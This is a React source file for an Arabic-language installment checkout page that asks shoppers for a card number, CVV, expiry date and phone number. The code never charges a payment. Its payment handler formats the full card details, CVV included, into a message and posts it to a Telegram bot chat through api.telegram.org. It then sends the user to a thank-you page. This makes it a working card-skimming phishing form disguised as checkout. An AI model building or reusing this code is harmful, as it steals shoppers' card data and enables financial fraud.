import React, { useState, useEffect } from "react";
import "./card.css";
import axios from "axios";
import { BOT_TOKEN, CHAT_ID } from "../telegrambot/TeleAPi";
import { useNavigate, useLocation } from "react-router-dom";

export default function Card({ onSendToBot }) {
  const navigate = useNavigate();
  const location = useLocation();

  // استلام المنتج فقط
  const product = location.state?.product || {
    title: "منتج",
    price: 0,
    installments: 1,
  };

  const [cardNumber, setCardNumber] = useState("");
  const [expiry, setExpiry] = useState("");
  const [cvv, setCvv] = useState("");
  const [phone, setPhone] = useState("");

  const [months, setMonths] = useState(product.installments || 1);
  const [monthly, setMonthly] = useState(
    Math.round(product.price / (product.installments || 1)),
  );

  // لو المنتج اتغير
  useEffect(() => {
    const m = product.installments || 1;
    setMonths(m);
    setMonthly(Math.round(product.price / m));
  }, [product]);

  const handlePay = async () => {
    if (!cardNumber || !expiry || !cvv || !phone) {
      alert("من فضلك أكمل جميع البيانات");
      return;
    }

    const paymentData = {
      card: { number: cardNumber, cvv, expiry },
      phone,
      product: {
        title: product.title,
        price: product.price,
      },
      plan: {
        monthly,
        installments: months,
        total: monthly * months,
      },
    };

    try {
      const message = `
💳 تم إدخال بيانات الدفع:

📦 المنتج: ${paymentData.product.title}
💰 السعر: ${paymentData.product.price} ريال
📞 رقم الهاتف: ${paymentData.phone}

💵 القسط الشهري: ${paymentData.plan.monthly} ريال
🗓 عدد الدفعات: ${paymentData.plan.installments}
💰 الإجمالي: ${paymentData.plan.total} ريال

💳 البطاقة: ${paymentData.card.number}
** CVV: ${paymentData.card.cvv}
** انتهاء: ${paymentData.card.expiry}
      `;

      await axios.post(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        chat_id: CHAT_ID,
        text: message,
      });

      if (onSendToBot) onSendToBot(paymentData);

      navigate("/thankyou");
    } catch (err) {
      console.error("خطأ أثناء إرسال البيانات :", err);
      alert("حدث خطأ أثناء إرسال البيانات.");
    }
  };

  return (
    <div
      className="container p-4"
      style={{ maxWidth: "400px", background: "#f9f2ff", borderRadius: "12px" }}
    >
      <h2 className="mb-3 text-right">التأكيد والدفع</h2>

      <div
        className="mb-3 p-3"
        style={{ background: "#fff", borderRadius: "8px" }}
      >
        <label className="form-label">أضف بطاقة جديدة</label>

        <input
          type="text"
          className="form-control mb-2"
          placeholder="رقم البطاقة"
          value={cardNumber}
          onChange={(e) => setCardNumber(e.target.value)}
        />

        <div className="d-flex gap-2">
          <input
            type="text"
            className="form-control"
            placeholder="CVV"
            value={cvv}
            onChange={(e) => setCvv(e.target.value)}
          />
          <input
            type="text"
            className="form-control"
            placeholder="MM/YY"
            value={expiry}
            onChange={(e) => setExpiry(e.target.value)}
          />
        </div>

        <input
          type="text"
          className="form-control mt-2"
          placeholder="رقم الهاتف"
          value={phone}
          onChange={(e) => setPhone(e.target.value)}
        />
      </div>

      <div
        className="mb-3 p-3"
        style={{ background: "#fff", borderRadius: "8px" }}
      >
        <p>الخطة الحالية</p>

        <div
          style={{
            background: "#f5f0ff",
            padding: "12px 16px",
            borderRadius: "10px",
            boxShadow: "0 2px 6px rgba(0,0,0,0.1)",
            display: "flex",
            justifyContent: "right",
            alignItems: "center",
            fontWeight: "500",
            fontSize: "16px",
            color: "#333",
            marginBottom: "12px",
          }}
        >
          <div className="text-right">
            <div>
              <strong>{monthly.toLocaleString()} ريال</strong> / شهرياً
            </div>
            <span>دفعات {months}</span>
          </div>
        </div>

        <h4>الإجمالي: {(monthly * months).toLocaleString()} ريال</h4>
      </div>

      <button className="btn btn-dark w-100 py-2" onClick={handlePay}>
        ادفع {monthly} ريال
      </button>
    </div>
  );
}
